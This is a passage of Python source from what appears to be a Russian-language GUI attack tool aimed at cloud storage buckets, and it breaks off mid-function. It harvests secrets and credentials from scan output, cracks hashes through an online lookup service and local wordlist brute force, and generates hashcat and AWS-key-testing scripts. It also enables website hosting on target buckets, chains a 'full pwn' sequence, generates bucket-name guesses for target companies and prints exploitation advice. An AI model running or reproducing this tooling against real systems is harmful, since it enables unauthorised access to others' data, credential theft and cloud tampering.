    def extract_secrets(self):
        """Извлечение секретов"""
        self.log("[*] Извлекаю секреты...")
        # Используем существующий метод поиска секретов в результатах
        self.find_secrets()
    
    def decrypt_hashes(self):
        """Попытка расшифровки найденных хешей"""
        content = self.terminal.get("1.0", "end")
        
        # Извлекаем уникальные хеши
        hashes = {
            'MD5': list(set(re.findall(r'\b[a-fA-F0-9]{32}\b', content))),
            'SHA1': list(set(re.findall(r'\b[a-fA-F0-9]{40}\b', content))),
            'SHA256': list(set(re.findall(r'\b[a-fA-F0-9]{64}\b', content))),
            'SHA512': list(set(re.findall(r'\b[a-fA-F0-9]{128}\b', content))),
            'Salted': list(set(re.findall(r'\b(?:[a-fA-F0-9]{32}|[a-fA-F0-9]{40}|[a-fA-F0-9]{64}|[a-fA-F0-9]{128})[:$][a-zA-Z0-9\.\/]{2,}\b', content) + 
                             re.findall(r'\b[a-zA-Z0-9\.\/]{2,}[:$](?:[a-fA-F0-9]{32}|[a-fA-F0-9]{40}|[a-fA-F0-9]{64}|[a-fA-F0-9]{128})\b', content)))
        }
        
        total = sum(len(h) for h in hashes.values())
        if total == 0:
            self.log("[!] Хеши не найдены в логах. Сначала выполните поиск секретов.")
            return
            
        self.log(f"\n[*] ЗАПУСК ОНЛАЙН-РАСШИФРОВКИ ({total} хешей)...")
        threading.Thread(target=self._decrypt_hashes_thread, args=(hashes,), daemon=True).start()

    def _decrypt_hashes_thread(self, hashes):
        import requests
        import hashlib
        decrypted = {}
        
        # Сохраняем соленые хеши отдельно
        if hashes.get('Salted'):
            self.log(f"[*] Найдено {len(hashes['Salted'])} соленых хешей (требуется Hashcat/John)")
            self.save_salted_hashes(hashes['Salted'])
        
        # MD5 - nitrxgen.net (Бесплатная база 15млрд+ хешей)
        if hashes['MD5']:
            self.log(f"[*] Проверяю {len(hashes['MD5'])} MD5 хешей (nitrxgen.net)...")
            for h in hashes['MD5']:
                try:
                    response = requests.get(f"https://www.nitrxgen.net/md5db/{h}", timeout=5)
                    if response.text:
                        decrypted[h] = response.text
                        self.log(f"   🔓 MD5 (Online): {h} -> {response.text}")
                except Exception:
                    pass
        
        # Локальный брутфорс если остались нерасшифрованные
        remaining_md5 = [h for h in hashes['MD5'] if h not in decrypted]
        remaining_sha1 = [h for h in hashes['SHA1'] if h not in decrypted]
        remaining_sha256 = [h for h in hashes['SHA256'] if h not in decrypted]
        remaining_sha512 = [h for h in hashes['SHA512'] if h not in decrypted]
        
        if any([remaining_md5, remaining_sha1, remaining_sha256, remaining_sha512]):
            wordlist_path = self.wordlist_entry.get().strip()
            
            if wordlist_path and os.path.exists(wordlist_path):
                self.log(f"\n[*] Онлайн не помог для {len(remaining_md5) + len(remaining_sha1)} хешей.")
                self.log(f"[*] Пробую локальный брутфорс по словарю: {os.path.basename(wordlist_path)}...")
                
                try:
                    with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
                        for line in f:
                            word = line.strip()
                            if not word: continue
                            
                            # MD5
                            if remaining_md5:
                                word_md5 = hashlib.md5(word.encode()).hexdigest()
                                if word_md5 in remaining_md5:
                                    decrypted[word_md5] = word
                                    remaining_md5.remove(word_md5)
                                    self.log(f"   🔓 MD5 (Local): {word_md5} -> {word}")
                            
                            # SHA1
                            if remaining_sha1:
                                word_sha1 = hashlib.sha1(word.encode()).hexdigest()
                                if word_sha1 in remaining_sha1:
                                    decrypted[word_sha1] = word
                                    remaining_sha1.remove(word_sha1)
                                    self.log(f"   🔓 SHA1 (Local): {word_sha1} -> {word}")
                            
                            # SHA256
                            if remaining_sha256:
                                word_sha256 = hashlib.sha256(word.encode()).hexdigest()
                                if word_sha256 in remaining_sha256:
                                    decrypted[word_sha256] = word
                                    remaining_sha256.remove(word_sha256)
                                    self.log(f"   🔓 SHA256 (Local): {word_sha256} -> {word}")
                            
                            # SHA512
                            if remaining_sha512:
                                word_sha512 = hashlib.sha512(word.encode()).hexdigest()
                                if word_sha512 in remaining_sha512:
                                    decrypted[word_sha512] = word
                                    remaining_sha512.remove(word_sha512)
                                    self.log(f"   🔓 SHA512 (Local): {word_sha512} -> {word}")
                            
                            if not any([remaining_md5, remaining_sha1, remaining_sha256, remaining_sha512]):
                                break
                except Exception as e:
                    self.log(f"[!] Ошибка чтения словаря: {e}")
            else:
                self.log(f"\n[!] Локальный словарь не выбран. Брутфорс пропущен.")
        
        if decrypted:
            self.log(f"\n✅ УСПЕШНО РАСШИФРОВАНО: {len(decrypted)}")
            self.save_decrypted_hashes(decrypted)
        else:
            self.log("\n[-] Не удалось расшифровать хеши.")

    def save_salted_hashes(self, salted_hashes):
        if not self.scan_folder:
            desktop_path = os.path.join(os.path.expanduser("~"), "Рабочий стол")
            self.scan_folder = os.path.join(desktop_path, f"scan_{int(time.time())}")
            os.makedirs(self.scan_folder, exist_ok=True)
            
        path = os.path.join(self.scan_folder, "SALTED_HASHES.txt")
        script_path = os.path.join(self.scan_folder, "run_hashcat.sh")
        
        try:
            normalized_hashes = []
            for h in salted_hashes:
                # Проверяем формат salt:hash (хеш в конце)
                if re.search(r'[:$][a-fA-F0-9]{32,128}$', h):
                    # Переворачиваем в hash:salt для Hashcat
                    separator = ':' if ':' in h else '$'
                    parts = h.rsplit(separator, 1)
                    if len(parts) == 2:
                        normalized_hashes.append(f"{parts[1]}:{parts[0]}")
                else:
                    # Уже hash:salt, просто нормализуем разделитель
                    normalized_hashes.append(h.replace('$', ':'))

            with open(path, 'w', encoding='utf-8') as f:
                for h in normalized_hashes:
                    f.write(f"{h}\n")
            
            # Создаем скрипт запуска Hashcat
            with open(script_path, 'w', encoding='utf-8') as f:
                f.write("#!/bin/bash\n")
                f.write("# Автоматически сгенерированный скрипт для Hashcat\n")
                f.write(f"HASH_FILE={os.path.basename(path)}\n\n")
                f.write("echo '🚀 Запуск перебора MD5 с солью...'\n")
                f.write("hashcat -m 10 -a 0 $HASH_FILE wordlist.txt --force # md5($pass.$salt)\n")
                f.write("hashcat -m 20 -a 0 $HASH_FILE wordlist.txt --force # md5($salt.$pass)\n\n")
                f.write("echo '🚀 Запуск перебора SHA1 с солью...'\n")
                f.write("hashcat -m 110 -a 0 $HASH_FILE wordlist.txt --force # sha1($pass.$salt)\n")
                f.write("hashcat -m 120 -a 0 $HASH_FILE wordlist.txt --force # sha1($salt.$pass)\n")
                f.write("echo '🚀 Запуск перебора SHA256 с солью...'\n")
                f.write("hashcat -m 1410 -a 0 $HASH_FILE wordlist.txt --force # sha256($pass.$salt)\n")
                f.write("hashcat -m 1420 -a 0 $HASH_FILE wordlist.txt --force # sha256($salt.$pass)\n")
                f.write("echo '🚀 Запуск перебора SHA512 с солью...'\n")
                f.write("hashcat -m 1710 -a 0 $HASH_FILE wordlist.txt --force # sha512($pass.$salt)\n")
                f.write("hashcat -m 1720 -a 0 $HASH_FILE wordlist.txt --force # sha512($salt.$pass)\n")
            
            os.chmod(script_path, 0o755)
            self.log(f"[✓] Соленые хеши сохранены для Hashcat: {path}")
            self.log(f"[✓] Скрипт запуска создан: {script_path}")
        except Exception as e:
            self.log(f"[!] Ошибка сохранения: {e}")

    def save_decrypted_hashes(self, decrypted):
        if not self.scan_folder:
            desktop_path = os.path.join(os.path.expanduser("~"), "Рабочий стол")
            self.scan_folder = os.path.join(desktop_path, f"scan_{int(time.time())}")
            os.makedirs(self.scan_folder, exist_ok=True)
            
        path = os.path.join(self.scan_folder, "DECRYPTED_HASHES.txt")
        try:
            with open(path, 'w', encoding='utf-8') as f:
                for h, p in decrypted.items():
                    f.write(f"{h}:{p}\n")
            self.log(f"[✓] Расшифрованные пароли сохранены: {path}")
        except Exception as e:
            self.log(f"[!] Ошибка сохранения: {e}")
    
    def host_website(self):
        """Хостинг веб-сайта"""
        bucket = self.bucket_entry.get().strip()
        bucket = self.get_target_bucket()
        if not bucket: return
        self.log(f"[*] Пытаюсь включить веб-хостинг: {bucket}")
        
        region_val = self.region_entry.get().strip() or 'us-east-1'
        success, msg = self.analyzer.connect_aws(provider=self.provider_var.get(), region=region_val)
        if not success: return
        
        try:
            self.analyzer.client.put_bucket_website(
                Bucket=bucket,
                WebsiteConfiguration={'IndexDocument': {'Suffix': 'index.html'}}
            )
            self.log(f"[+] Веб-хостинг включен! URL: http://{bucket}.s3-website-us-east-1.amazonaws.com")
        except Exception as e:
            self.log(f"[!] Ошибка включения хостинга: {e}")
    
    def full_pwn(self):
        """Полный pwn"""
        self.log("[*] Запускаю полный pwn...")
        # Последовательный запуск всех атак
        self.log("1. Включение веб-хостинга...")
        self.host_website()
        self.log("2. Перечисление объектов...")
        self.enumerate_bucket()
        self.log("3. Анализ ACL...")
        self.analyze_acl()
        self.log("[✓] PWN завершен")
    
    def real_analysis(self):
        """Реальный анализ S3 через AWS API"""
        bucket_val = self.bucket_entry.get().strip()
        provider_val = self.provider_var.get()
        region_val = self.region_entry.get().strip() or 'us-east-1'
        
        if not bucket_val:
            self.log("[!] Введите имя бакета!")
            return
        
        self.log(f"\n[*] НАЧИНАЮ REAL S3 АНАЛИЗ: {bucket_val}")
        self.log(f"[*] Провайдер: {provider_val} ({region_val})")
        self.log("[*] Подключаюсь к API...")
        
        # Подключаемся к AWS
        success, msg = self.analyzer.connect_aws(provider=provider_val, region=region_val)
        self.log(f"{msg}")
        
        if not success:
            self.log("[!] Используйте 'aws configure' или установите переменные окружения")
            return
        
        # Запускаем анализ в отдельном потоке
        threading.Thread(target=self.run_real_analysis, args=(bucket_val,), daemon=True).start()
    
    def run_real_analysis(self, bucket_name):
        """Поток для реального анализа"""
        try:
            success, result = self.analyzer.analyze_bucket(bucket_name)
            
            if success:
                if isinstance(result, dict):
                    # Обновляем метрики на вкладке Аналитика
                    try:
                        self.metrics["Счет"].set(str(result.get('score', 0)))
                        self.metrics["Уровень угрозы"].set(str(result.get('risk_level', 'UNKNOWN')))
                        self.metrics["Публичный доступ"].set("Да" if result.get('acl', {}).get('public') else "Нет")
                        self.metrics["Найдено секретов"].set(str(len(result.get('secrets_found', []))))
                        self.metrics["Количество файлов"].set(str(len(result.get('objects', []))))
                    except Exception as e:
                        self.log(f"[!] Ошибка обновления метрик: {e}")

                    # Выводим результаты
                    self.log(f"\n{'='*60}")
                    self.log(f"🎯 РЕЗУЛЬТАТЫ АНАЛИЗА S3 БАКЕТА")
                    self.log(f"{'='*60}")
                    
                    self.log(f"📦 Бакет: {result.get('bucket')}")
                    self.log(f"📊 Уровень риска: {result.get('risk_level', 'UNKNOWN')}")
                    self.log(f"🏆 Скор: {result.get('score', 0)}/100\n")
                    
                    # ACL issues
                    acl = result.get('acl', {})
                    if acl.get('public'):
                        self.log("🔴 НАЙДЕН ПУБЛИЧНЫЙ ДОСТУП!")
                    for issue in acl.get('issues', []):
                        self.log(f"⚠  {issue}")
                    
                    # Policy issues
                    policy = result.get('policy', {})
                    for issue in policy.get('issues', []):
                        self.log(f"⚠  {issue}")
                    
                    # Secrets
                    secrets = result.get('secrets_found', [])
                    if secrets:
                        self.log(f"\n🔐 НАЙДЕНЫ СЕКРЕТЫ ({len(secrets)}):")
                        for secret in secrets:
                            self.log(f"   • {secret.get('type')}: {secret.get('match')[:30]}...")
                    
                    # Objects
                    objects = result.get('objects', [])
                    sensitive = sum(1 for obj in objects if obj.get('sensitive'))
                    self.log(f"\n📁 Объектов: {len(objects)}")
                    self.log(f"🔒 Чувствительных: {sensitive}")
                    
                    # Эксплойт рекомендации
                    self.log(f"\n💀 РЕКОМЕНДАЦИИ ПО ЭКСПЛОЙТУ:")
                    if acl.get('public'):
                        self.log("   1. Бакет публичный - можно читать файлы напрямую")
                        self.log("   2. Используй: aws s3 ls s3://bucket --recursive")
                    
                    if secrets:
                        self.log("   3. Найденные секреты можно использовать для доступа к другим сервисам")
                    
                    self.log(f"\n{'='*60}")
                    
                    # Сохраняем в файл
                    self.save_analysis_report(result)
                    
                else:
                    self.log(f"[*] Результат: {result}")
            else:
                self.log(f"[!] Ошибка: {result}")
                
        except Exception as e:
            self.log(f"[!] Ошибка анализа: {str(e)}")
    
    def save_analysis_report(self, result):
        """Сохранение отчета анализа"""
        if not self.scan_folder:
            desktop_path = os.path.join(os.path.expanduser("~"), "Рабочий стол")
            self.scan_folder = os.path.join(desktop_path, f"scan_{int(time.time())}")
            os.makedirs(self.scan_folder, exist_ok=True)
        
        report_path = os.path.join(self.scan_folder, "s3_analysis_report.json")
        
        try:
            report_content = json.dumps(result, indent=2, default=str)
            with open(report_path, 'w', encoding='utf-8') as f:
                f.write(report_content)
            
            self.log(f"[✓] Отчет сохранен: {report_path}")
            
            # Обновляем вкладку отчетов
            self.report_text.delete("1.0", "end")
            self.report_text.insert("1.0", report_content)
        except Exception as e:
            self.log(f"[!] Ошибка сохранения отчета: {str(e)}")
    
    def test_permissions(self):
        """Тест разрешений на бакете"""
        bucket_val = self.bucket_entry.get().strip()
        if not bucket_val:
            self.log("[!] Введите имя бакета!")
            return
        
        self.log(f"\n[*] ТЕСТИРУЮ РАЗРЕШЕНИЯ: {bucket_val}")
        
        # Подключаемся к AWS
        region_val = self.region_entry.get().strip() or 'us-east-1'
        success, msg = self.analyzer.connect_aws(provider=self.provider_var.get(), region=region_val)
        if not success:
            self.log(f"{msg}")
            return
        
        threading.Thread(target=self.run_permissions_test, args=(bucket_val,), daemon=True).start()
    
    def run_permissions_test(self, bucket_name):
        """Поток для теста разрешений"""
        try:
            permissions = self.analyzer.test_permissions(bucket_name)
            
            self.log(f"\n{'='*60}")
            self.log(f"🔐 РЕЗУЛЬТАТЫ ТЕСТА РАЗРЕШЕНИЙ")
            self.log(f"{'='*60}")
            
            for perm, has_perm in permissions.items():
                icon = "✅" if has_perm else "❌"
                perm_name = perm.replace('_', ' ').title()
                self.log(f"{icon} {perm_name}: {'ДА' if has_perm else 'НЕТ'}")
            
            # Анализ комбинаций разрешений
            self.log(f"\n💡 АНАЛИЗ КОМБИНАЦИЙ:")
            
            if permissions['write_object'] and permissions['delete_object']:
                self.log("🔴 КРИТИЧЕСКОЕ: Полный контроль над объектами (запись+удаление)")
            
            if permissions['write_object'] and not permissions['delete_object']:
                self.log("🟠 ВЫСОКОЕ: Можно загружать файлы, но не удалять")
            
            if permissions['list_objects'] and permissions['read_object']:
                self.log("🟡 СРЕДНЕЕ: Можно просматривать и читать файлы")
            
            if not any(permissions.values()):
                self.log("🟢 НИЗКОЕ: Нет доступа к бакету")
            
            self.log(f"\n{'='*60}")
            
        except Exception as e:
            self.log(f"[!] Ошибка теста разрешений: {str(e)}")
    
    def find_secrets(self):
        """Поиск секретов в результатах сканирования"""
        content = self.terminal.get("1.0", "end")
        
        self.log(f"\n[*] ПОИСК СЕКРЕТОВ В РЕЗУЛЬТАТАХ...")
        
        # Паттерны для поиска
        patterns = {
            'AWS Access Key': r'AKIA[0-9A-Z]{16}',
            'AWS Secret Key': r'[0-9a-zA-Z/+]{40}',
            'Private Key': r'-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----',
            'JWT Token': r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}',
            'Database URL': r'(mysql|postgresql|mongodb)://[^:\s]+:[^@\s]+@[^/\s]+/[^\s]+',
            'API Key': r'(api[_-]?key|secret[_-]?key)[=:\s]+["\']?[A-Za-z0-9_-]{20,}["\']?',
            'Crypto Wallet': r'[13][a-km-zA-HJ-NP-Z1-9]{25,34}|0x[a-fA-F0-9]{40}',
            'Email': r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}',
            'MD5 Hash': r'\b[a-fA-F0-9]{32}\b',
            'SHA1 Hash': r'\b[a-fA-F0-9]{40}\b',
            'SHA256 Hash': r'\b[a-fA-F0-9]{64}\b',
            'SHA512 Hash': r'\b[a-fA-F0-9]{128}\b',
            'Bcrypt Hash': r'\$2[ayb]\$.{56}',
            'Salted MD5': r'\b[a-fA-F0-9]{32}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'Salted SHA1': r'\b[a-fA-F0-9]{40}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'Salted SHA256': r'\b[a-fA-F0-9]{64}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'Salted SHA512': r'\b[a-fA-F0-9]{128}[:$][a-zA-Z0-9\.\/]{2,}\b',
            'Salted MD5 (Rev)': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{32}\b',
            'Salted SHA1 (Rev)': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{40}\b',
            'Salted SHA256 (Rev)': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{64}\b',
            'Salted SHA512 (Rev)': r'\b[a-zA-Z0-9\.\/]{2,}[:$][a-fA-F0-9]{128}\b'
        }
        
        found_secrets = {}
        
        for name, pattern in patterns.items():
            matches = re.findall(pattern, content, re.IGNORECASE)
            if matches:
                found_secrets[name] = list(set(matches))[:5]  # Уникальные, первые 5
        
        if found_secrets:
            self.log(f"\n🔐 НАЙДЕНЫ СЕКРЕТЫ:")
            self.log(f"{'='*60}")
            
            for secret_type, secrets in found_secrets.items():
                self.log(f"📌 {secret_type} ({len(secrets)}):")
                for secret in secrets[:3]:  # Показываем первые 3
                    preview = str(secret)[:50] + "..." if len(str(secret)) > 50 else str(secret)
                    self.log(f"   • {preview}")
            
            # Сохраняем секреты
            self.save_found_secrets(found_secrets)
            
            self.log(f"\n💀 РЕКОМЕНДАЦИИ:")
            if 'AWS Access Key' in found_secrets:
                self.log("   1. Проверьте ключи AWS через: aws sts get-caller-identity")
            if 'Private Key' in found_secrets:
                self.log("   2. Приватные ключи можно использовать для SSH доступа")
            if 'Database URL' in found_secrets:
                self.log("   3. Подключитесь к базе данных напрямую")
            
            self.log(f"\n{'='*60}")
        else:
            self.log("[✓] Секреты не найдены")
    
    def save_found_secrets(self, secrets):
        """Сохранение найденных секретов"""
        if not self.scan_folder:
            desktop_path = os.path.join(os.path.expanduser("~"), "Рабочий стол")
            self.scan_folder = os.path.join(desktop_path, f"scan_{int(time.time())}")
            os.makedirs(self.scan_folder, exist_ok=True)
        
        secrets_path = os.path.join(self.scan_folder, "SECRETS_FOUND.json")
        
        try:
            with open(secrets_path, 'w', encoding='utf-8') as f:
                json.dump(secrets, f, indent=2, default=str)
            
            self.log(f"[✓] Секреты сохранены: {secrets_path}")
            
            # Создаем скрипт для проверки AWS ключей
            if 'AWS Access Key' in secrets:
                self.create_aws_check_script(secrets['AWS Access Key'])
                
        except Exception as e:
            self.log(f"[!] Ошибка сохранения секретов: {str(e)}")
    
    def create_aws_check_script(self, aws_keys):
        """Создание скрипта для проверки AWS ключей"""
        if not self.scan_folder:
            return
        
        script_path = os.path.join(self.scan_folder, "check_aws_keys.sh")
        
        with open(script_path, 'w', encoding='utf-8') as f:
            f.write("#!/bin/bash\n")
            f.write("# Скрипт для проверки AWS ключей\n")
            f.write("echo 'Проверка AWS ключей...'\n\n")
            
            for i, key in enumerate(aws_keys, 1):
                f.write(f"echo '[{i}/{len(aws_keys)}] Проверяю ключ: {key[:10]}...'\n")
                f.write(f"AWS_ACCESS_KEY_ID={key} AWS_SECRET_ACCESS_KEY=FAKE_KEY \\\n")
                f.write(f"  aws sts get-caller-identity 2>&1 | grep -q 'InvalidClientTokenId' \\\n")
                f.write(f"  && echo '    ❌ Неверный ключ' \\\n")
                f.write(f"  || echo '    ⚠  Ключ может быть валидным (нужен правильный secret)'\n")
                f.write(f"sleep 0.5\n\n")
        
        os.chmod(script_path, 0o755)
        self.log(f"[✓] Скрипт проверки ключей: {script_path}")
    
    def run_s3scanner(self):
        """Запуск внешнего s3scanner"""
        bucket_val = self.bucket_entry.get().strip()
        if not bucket_val:
            self.log("[!] Введите имя бакета!")
            return
        
        self.log(f"\n[*] ЗАПУСК S3SCANNER: {bucket_val}")
        self.log("[*] Используется внешний s3scanner...")
        
        # Запускаем в отдельном потоке
        threading.Thread(target=self.run_s3scanner_thread, args=(bucket_val,), daemon=True).start()
    
    def run_s3scanner_thread(self, bucket_name):
        """Поток для s3scanner"""
        try:
            # Получаем версию s3scanner
            version = self.s3scanner.get_scanner_version()
            self.log(f"[*] Версия s3scanner: {version}")
            
            # Запускаем сканирование
            success, result = self.s3scanner.scan_bucket(bucket_name)
            
            if success:
                self.log(f"\n{'='*60}")
                self.log(f"🛠️ РЕЗУЛЬТАТЫ S3SCANNER")
                self.log(f"{'='*60}")
                
                if isinstance(result, dict):
                    if "output" in result:
                        # Обычный текстовый вывод
                        for line in result["output"].split('\n'):
                            if line.strip():
                                self.log(f"   {line}")
                    else:
                        # JSON результат
                        self.log(f"📊 Найдено результатов: {len(result) if isinstance(result, list) else 1}")
                        for key, value in result.items():
                            self.log(f"   {key}: {value}")
                else:
                    self.log(f"   {result}")
                
                self.log(f"\n{'='*60}")
                self.log("[✓] S3Scanner завершен!")
                
            else:
                self.log(f"[!] Ошибка S3Scanner: {result}")
                
        except Exception as e:
            self.log(f"[!] Ошибка запуска S3Scanner: {str(e)}")
    
    def clear_all_filters(self):
        """Очистка всех фильтров"""
        for var in self.storage_filters.values():
            var.set(False)
        for var in self.data_filters.values():
            var.set(False)
        for var in self.provider_filters.values():
            var.set(False)
        self.log("[*] Все фильтры очищены")
    
    def select_all_filters(self):
        """Выбор всех фильтров"""
        for var in self.storage_filters.values():
            var.set(True)
        for var in self.data_filters.values():
            var.set(True)
        for var in self.provider_filters.values():
            var.set(True)
        self.log("[*] Все фильтры выбраны")
    
    def get_active_filters(self):
        """Получение активных фильтров"""
        active_storage = {name for name, var in self.storage_filters.items() if var.get()}
        active_data = {name for name, var in self.data_filters.items() if var.get()}
        active_providers = {name for name, var in self.provider_filters.items() if var.get()}
        
        return active_storage, active_data, active_providers
    
    def apply_filters_to_results(self, results):
        """Применение фильтров к результатам"""
        storage_filters, data_filters, provider_filters = self.get_active_filters()
        filter_mode = self.filter_mode.get()
        
        if not any([storage_filters, data_filters, provider_filters]):
            return results
        
        if filter_mode == "exclude":
            # Режим исключения - убираем выбранные типы
            filtered = self.filters.filter_results_exclude(
                results, 
                storage_filters, 
                data_filters, 
                provider_filters
            )
            self.log(f"[*] Исключение: {len(results)} → {len(filtered)} результатов")
        else:
            # Режим включения - оставляем только выбранные типы
            filtered = self.filters.filter_results(
                results, 
                storage_filters, 
                data_filters, 
                provider_filters
            )
            self.log(f"[*] Включение: {len(results)} → {len(filtered)} результатов")
        
        return filtered
    
    def apply_filters(self):
        """Применение фильтров к текущим результатам"""
        storage_filters, data_filters, provider_filters = self.get_active_filters()
        filter_mode = self.filter_mode.get()
        
        self.log("\n[*] ПРИМЕНЕНИЕ ФИЛЬТРОВ ПОИСКА")
        self.log(f"{'='*60}")
        
        if not any([storage_filters, data_filters, provider_filters]):
            self.log("[!] Не выбрано ни одного фильтра")
            return
        
        # Показываем режим и активные фильтры
        mode_text = "❌ ИСКЛЮЧЕНИЕ" if filter_mode == "exclude" else "✅ ВКЛЮЧЕНИЕ"
        self.log(f"🎯 Режим: {mode_text}")
        
        if storage_filters:
            self.log(f"📦 Типы хранилища: {', '.join(storage_filters)}")
        if data_filters:
            self.log(f"📄 Типы данных: {', '.join(data_filters)}")
        if provider_filters:
            self.log(f"☁️ Провайдеры: {', '.join(provider_filters)}")
        
        # Демонстрация работы фильтров с расширенными примерами
        sample_results = [
            {"filename": "config.env", "type": "configuration", "provider": "aws"},
            {"filename": "database.sql", "type": "database", "provider": "google"},
            {"filename": "backup.zip", "type": "archive", "provider": "aws"},
            {"filename": "secret.key", "type": "secret", "provider": "azure"},
            {"filename": "photo.jpg", "type": "media", "provider": "aws"},
            {"filename": "video.mp4", "type": "media", "provider": "google"},
            {"filename": "document.pdf", "type": "document", "provider": "aws"},
            {"filename": "script.py", "type": "script", "provider": "azure"}
        ]
        
        self.log(f"\n📊 ИСХОДНЫЕ ФАЙЛЫ ({len(sample_results)}):")
        for result in sample_results:
            self.log(f"   • {result['filename']} ({result['type']})")
        
        filtered = self.apply_filters_to_results(sample_results)
        
        self.log(f"\n🎯 РЕЗУЛЬТАТЫ ФИЛЬТРАЦИИ ({len(filtered)}):")
        if filtered:
            for result in filtered:
                self.log(f"   • {result['filename']} ({result['type']})")
        else:
            self.log("   (нет результатов)")
        
        self.log(f"\n{'='*60}")
        self.log("[✓] Фильтры применены!")
    
    def browse_wordlist_file(self):
        """Выбор wordlist файла через диалог"""
        file_path = filedialog.askopenfilename(
            title="Выберите wordlist файл",
            filetypes=[
                ("Text files", "*.txt"),
                ("All files", "*.*")
            ]
        )
        
        if file_path:
            self.wordlist_entry.delete(0, 'end')
            self.wordlist_entry.insert(0, file_path)
            self.log(f"[*] Выбран wordlist файл: {os.path.basename(file_path)}")
            
            # Показываем информацию о файле
            try:
                with open(file_path, 'r', encoding='utf-8') as f:
                    lines = sum(1 for _ in f)
                self.log(f"[*] Количество строк в wordlist: {lines}")
            except Exception as e:
                self.log(f"[!] Ошибка чтения файла: {str(e)}")
    
    def setup_drag_drop(self):
        """Настройка drag-and-drop для wordlist поля"""
        if DND_AVAILABLE:
            try:
                # Пытаемся настроить drag-and-drop, если доступен tkinterdnd2
                self.wordlist_entry.drop_target_register(tkdnd.DND_FILES)
                self.wordlist_entry.dnd_bind('<<Drop>>', self.on_file_drop)
                self.log("[*] Drag-and-drop активирован для wordlist поля")
            except Exception as e:
                self.log(f"[!] Ошибка настройки drag-and-drop: {str(e)}")
        else:
            self.log("[*] Drag-and-drop недоступен (установите tkinterdnd2)")
    
    def on_file_drop(self, event):
        """Обработка перетаскивания файла"""
        try:
            # Получаем путь к файлу
            file_path = event.data.strip('{}')
            
            # Проверяем что это текстовый файл
            if file_path.lower().endswith(('.txt', '.list', '.wordlist')):
                self.wordlist_entry.delete(0, 'end')
                self.wordlist_entry.insert(0, file_path)
                self.log(f"[*] Загружен wordlist файл: {os.path.basename(file_path)}")
                
                # Показываем информацию о файле
                try:
                    with open(file_path, 'r', encoding='utf-8') as f:
                        lines = sum(1 for _ in f)
                    self.log(f"[*] Количество строк в wordlist: {lines}")
                except Exception as e:
                    self.log(f"[!] Ошибка чтения файла: {str(e)}")
            else:
                self.log("[!] Поддерживаются только текстовые файлы (.txt, .list, .wordlist)")
                
        except Exception as e:
            self.log(f"[!] Ошибка обработки файла: {str(e)}")
            
    def open_name_generator(self):
        """Открыть генератор имен бакетов"""
        dialog = ctk.CTkInputDialog(text="Введите домен или название компании:\n(например: google.com или tesla)", title="Генератор имен")
        target = dialog.get_input()
        
        if target:
            self.generate_bucket_permutations(target)

    def generate_bucket_permutations(self, target):
        """Генерация перестановок имен бакетов"""
        target = target.strip().lower()
        if not target:
            return
            
        # Очистка от протоколов
        target = re.sub(r'^https?://', '', target)
        target = re.sub(r'/$', '', target)
        
        base_names = []
        if '.' in target:
            parts = target.split('.')
            base_names.append(parts[0]) # google
            base_names.append(target.replace('.', '')) # googlecom
            base_names.append(target.replace('.', '-')) # google-com
            base_names.append(target) # google.com
        else:
            base_names.append(target)
            
        # Словарь популярных суффиксов/префиксов
        keywords = [
            'backup', 'backups', 'bak', 'archive', 'data', 'db', 'database', 'sql', 'dump',
            'logs', 'log', 'access-logs', 'error-logs',
            'dev', 'development', 'prod', 'production', 'stage', 'staging', 'test', 'testing', 'qa',
            'assets', 'static', 'media', 'images', 'img', 'files', 'upload', 'uploads',
            'public', 'private', 'secret', 'conf', 'config', 'configuration',
            'internal', 'corp', 'admin', 'sys', 'system', 'ops', 'devops'
        ]
        
        separators = ['-', '.', '_', '']
        
        permutations = set()
        
        for base in base_names:
            permutations.add(base)
            for keyword in keywords:
                for sep in separators:
                    # Prefix
                    permutations.add(f"{keyword}{sep}{base}")
                    # Suffix
                    permutations.add(f"{base}{sep}{keyword}")
        
        # Сохранение в файл
        output_file = "generated_buckets.txt"
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                for name in sorted(permutations):
                    f.write(f"{name}\n")
            
            self.log(f"[✓] Сгенерировано {len(permutations)} имен бакетов")
            self.log(f"[✓] Сохранено в: {os.path.abspath(output_file)}")
            
            self.log(f"\n📋 ПРЕВЬЮ (первые 10):")
            for name in sorted(list(permutations))[:10]:
                self.log(f"   • {name}")
            self.log(f"   ... и еще {len(permutations)-10}")
            
            # Автоматически подставляем в поле wordlist
            self.wordlist_entry.delete(0, 'end')
            self.wordlist_entry.insert(0, os.path.abspath(output_file))
            self.log(f"[ℹ️] Нажмите кнопку 👁️, чтобы открыть полный список.")
            
        except Exception as e:
            self.log(f"[!] Ошибка сохранения: {e}")
            
    def open_current_wordlist(self):
        """Открыть текущий wordlist файл"""
        import subprocess
        import platform
        
        path = self.wordlist_entry.get().strip()
        if path and os.path.exists(path):
            try:
                if platform.system() == "Windows":
                    os.startfile(path)
                elif platform.system() == "Darwin":
                    subprocess.run(["open", path])
                else:
                    subprocess.run(["xdg-open", path])
                self.log(f"[*] Открываю файл: {path}")
            except Exception as e:
                self.log(f"[!] Не удалось открыть файл: {e}")
        else:
            self.log("[!] Файл не найден или путь пуст")
    
    def wordlist_scan(self):
        """Сканирование по wordlist файлу"""
        wordlist_path = self.wordlist_entry.get().strip()
        
        if not wordlist_path:
            # Попробуем найти дефолтные файлы
            defaults = ["target.txt", "s3_specialized_lists.txt"]
            for default in defaults:
                if os.path.exists(os.path.join(os.path.dirname(__file__), default)):
                    wordlist_path = os.path.join(os.path.dirname(__file__), default)
                    self.log(f"[*] Использую дефолтный wordlist: {default}")
                    self.wordlist_entry.delete(0, 'end')
                    self.wordlist_entry.insert(0, wordlist_path)
                    break
            
            if not wordlist_path:
                self.log("[!] Укажите путь к wordlist файлу!")
                return
        
        if not os.path.exists(wordlist_path):
            self.log("[!] Wordlist файл не найден!")
            return
        
